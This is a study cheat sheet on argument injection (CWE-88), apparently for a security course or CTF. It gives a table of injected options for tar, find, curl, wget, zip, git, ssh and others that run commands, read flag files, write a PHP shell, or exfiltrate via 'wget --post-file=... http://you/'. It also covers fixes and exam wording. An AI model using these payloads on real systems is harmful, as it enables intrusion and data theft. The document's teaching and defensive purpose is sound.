# Argument injection (CWE-88) & living off the land

The program is fixed, but your input becomes **its options**. Even without shell metacharacters,
an argument starting with `-` (or a filename the shell globs into an option) changes behaviour.

## Find it
Input lands in a command line as a filename/dir/URL/pattern: backups (`tar`, `zip`, `rsync`),
search (`grep`, `find`), fetchers (`curl`, `wget`, `git clone`), converters (`convert`, `ffmpeg`),
`ssh`, `sendmail`.

## Payloads by tool (more at GTFOBins: https://gtfobins.github.io)
| Tool | Injected argument | Effect |
|---|---|---|
| `tar` | `--checkpoint=1 --checkpoint-action=exec=sh\ -c\ 'id'` | run command (deck example) |
| `tar` (wildcard `tar cf x *`) | create files named `--checkpoint=1` and `--checkpoint-action=exec=sh x.sh` | same, via glob |
| `find` | `-exec cat /flag/flag ;` / `-exec sh -c 'id' \;` | run command |
| `curl` | `-o /var/www/html/s.php http://you/s.php`, `-K /flag/flag`, `file:///flag/flag` | write / read |
| `wget` | `--post-file=/flag/flag http://you/`, `-O /var/www/html/s.php` | exfil / write |
| `zip` | `-T -TT 'sh -c id'` | run command |
| `rsync` | `-e 'sh -c id'` | run command |
| `git` | `--upload-pack='sh -c id'`, `-c core.sshCommand=...` | run command |
| `ssh` | `-oProxyCommand=sh -c id` | run command |
| `sendmail` | `-OQueueDirectory=/tmp -X/var/www/html/s.php` | write file |
| `grep` | `-r . /flag` / `-f /flag/flag` | read |
| `ls` via glob `*` | file named `-la` | option smuggling (deck demo) |

## Defence vocabulary (for write-ups)
Pass `--` before user operands, use argument arrays, allowlist values.

Seen in: `inj5` (NightPack: `tar czf /tmp/backup.tgz <dir>` — here plain `;` works, but tar options
also would), deck: CVE-2020-9478 (Rubrik unquoted `$destDir`).

## Why it happens
Even without a shell, if user input is passed as an argument and **starts with `-`**, the program
reads it as an **option**. Many tools have options that run commands or write files
(`tar --checkpoint-action=exec=`, `find -exec`, `curl -o`, `git -c core.sshCommand=`, `zip -TT`).
```python
subprocess.run(["tar", "czf", "/tmp/b.tgz", user_dir])   # user_dir = "--checkpoint-action=exec=sh x.sh"
```

## Fix
- Put `--` before user values (`["tar", "czf", out, "--", user_dir]`) so they can't be options.
- Validate the value (no leading `-`, must be an existing allowed path); prefer libraries (`tarfile`).

**Explain it (exam)**: "Argument injection (CWE-88): the directory name is passed to tar, and a value
starting with `--` is parsed as an option that executes a command. Fix: `--` end-of-options marker and
input validation."
